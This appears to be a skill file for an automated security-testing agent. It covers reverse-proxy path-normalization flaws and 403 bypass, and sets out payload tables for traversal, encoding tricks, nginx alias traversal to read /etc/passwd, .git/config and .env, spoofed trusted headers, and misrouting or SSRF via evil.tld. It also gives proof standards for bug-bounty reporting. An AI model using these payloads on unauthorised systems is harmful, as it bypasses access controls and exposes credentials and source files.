---
name: proxy_path_confusion
description: Reverse-proxy and path-normalization flaws — 403/ACL bypass, nginx alias traversal and off-by-slash, ..; and matrix params on Tomcat/Spring, trusted-header spoofing, misrouting to internal backends
---

# Proxy Path Confusion and 403 Bypass

Most modern apps sit behind a chain: CDN → load balancer/WAF → reverse proxy
(nginx, Envoy, Traefik, HAProxy, ingress) → app server (Tomcat, Gunicorn, Node).
Each hop parses the path and headers differently. When the hop that **enforces**
access (deny `/admin`, require auth on `/internal`) reads the request differently
from the hop that **routes** it, you reach what was blocked.

## Attack surface

- Any `401`/`403` on a path that exists: `/admin`, `/actuator`, `/internal`, `/api/private`, `/manager/html`, `/server-status`, `/metrics`, `/debug`, `/.git`.
- Static-file locations served by nginx (`/static`, `/assets`, `/files`, `/media`).
- Microservice gateways that prefix-route (`/api/users/` → users-svc).
- Headers the edge sets and the app trusts: `X-Forwarded-For`, `X-Real-IP`, `X-Original-URL`, `X-Rewrite-URL`, `X-Forwarded-Prefix`, `X-Forwarded-Host`, `X-Forwarded-Proto`, `X-Forwarded-User`, `X-Auth-Request-*`, `X-Envoy-*`.

## Detection — probe and signal

Baseline: the blocked request's status, length and body. Signal = a **different**
response that serves the protected resource (not just a different error page).

### Path normalization

| Variant of `/admin` | Typical parser gap |
|---|---|
| `/admin/`, `/admin/.`, `//admin`, `/./admin`, `/admin/./` | trailing/duplicate slash and dot segments |
| `/%61dmin`, `/admin%2f`, `/%2fadmin`, `/admin%252f` | encoded chars decoded by one hop only |
| `/ADMIN`, `/Admin` | case-insensitive backend (IIS, some Spring configs) |
| `/admin;`, `/admin;foo=bar`, `/admin..;/`, `/public/..;/admin` | Tomcat/Jetty/Spring path parameters: proxy sees `/public/..;/admin`, Tomcat sees `/admin` |
| `/admin%00`, `/admin%20`, `/admin%09`, `/admin.json`, `/admin.css`, `/admin?`, `/admin#` | extension/suffix rules, null/space trimming |
| `/static/../admin`, `/static/%2e%2e/admin`, `/static/..%2fadmin` | traversal through an allowed prefix |
| `/admin/..%2f..%2f` with `merge_slashes off` | nginx vs backend disagreement |
| `/api/v1/../v2/admin` | gateway routes by prefix, backend resolves dot segments |
| `/admin` with `X-Original-URL: /admin` sent to `/` (and `X-Rewrite-URL`) | IIS/Symfony/Zend honour override headers |
| Method swap: `POST`/`HEAD`/`OPTIONS`/`TRACE`/`PATCH`, `X-HTTP-Method-Override: GET` | ACL only on GET |
| HTTP/1.0 without Host, absolute URI `GET http://internal/admin HTTP/1.1` | different vhost/routing |

### nginx specifics

| Probe | Signal |
|---|---|
| **Off-by-slash alias**: `location /static { alias /var/www/static/; }` → `/static../app/settings.py` | file outside the static dir returned (source code, `.env`) |
| `/static../.git/config`, `/files../etc/passwd` (one level) | same |
| `merge_slashes off` + `//` paths | auth location not matched |
| `$uri` in `proxy_pass`/`return` with `%0d%0a` | CRLF/header injection (see `header_injection`) |
| `proxy_pass http://backend$request_uri` vs `$uri` | double-decoding into the backend |

### Trusted-header spoofing

| Header | Signal |
|---|---|
| `X-Forwarded-For: 127.0.0.1` (also `X-Real-IP`, `X-Client-IP`, `True-Client-IP`, `Forwarded: for=127.0.0.1`, `X-Originating-IP`) | IP-allowlisted admin opens |
| `X-Forwarded-User: admin`, `X-Remote-User`, `X-Auth-Request-Email`, `X-Authenticated-User` | app trusts an auth header the proxy should set and strip |
| `X-Forwarded-Host: internal` / `Host: localhost` | routed to an internal vhost |
| `X-Forwarded-Prefix: /admin` | path prefix trusted |

### Misrouting

| Probe | Signal |
|---|---|
| `Host: <internal service name>` (from JS, errors, `Via`, k8s naming) | response from a different backend |
| `/api/users/..%2f..%2finternal-svc/` | gateway forwards to another service |
| `GET @internal/path`, `GET /path@evil.tld` in proxy_pass-to-variable setups | SSRF through the proxy (see `ssrf`) |

Automate the matrix rather than hand-typing it: `ffuf` with a variant wordlist on
the path segment (`-mc all -fs <baseline size>`), and `httpx -path` for many hosts.
Reference: `search_payload_reference(query="403 bypass nginx", topic="reverse_proxy")`.

## Real-world patterns

`search_disclosed_reports(query="nginx alias traversal")`, `query="403 bypass"`, `query="reverse proxy"`:

- QIWI #455858, Mail.ru #446330 — nginx alias traversal.
- GSA #268382 — nginx misconfiguration served PHP source code.
- Kindred #1632973 — reverse-proxy misconfiguration led to 1-click account takeover.
- Shopify #429617 — reverse-proxy misroute leaked an `X-Shopify-Access-Token` header.
- Mail.ru #1056676 — bypassing the reverse proxy to reach admin.
- Informatica #1004007 — `..;` bypass reached Tomcat scripts unauthenticated.

## Proof standard

- Baseline request (403/401) and the bypass request side by side, identical except for the variant, with the bypass returning **protected content** (admin UI data, config, source, internal API response).
- Show what that access enables (read users, change settings, credentials in a file). A bypass to an empty page or a login form is not impact.
- For trusted-header spoofing, show the same request without the header is denied.

## Anti-patterns

- Treating a 200 from a catch-all SPA shell (`index.html` for every path) as a bypass. Compare bodies, not statuses.
- Reporting `/admin` returning 302 to login after a variant as "bypass".
- Reporting version banners (`Server: nginx/1.18`) as findings — feed them into `cve_queue` instead.
- Fuzzing thousands of variants per host at high rate; the matrix above is ~60 requests.
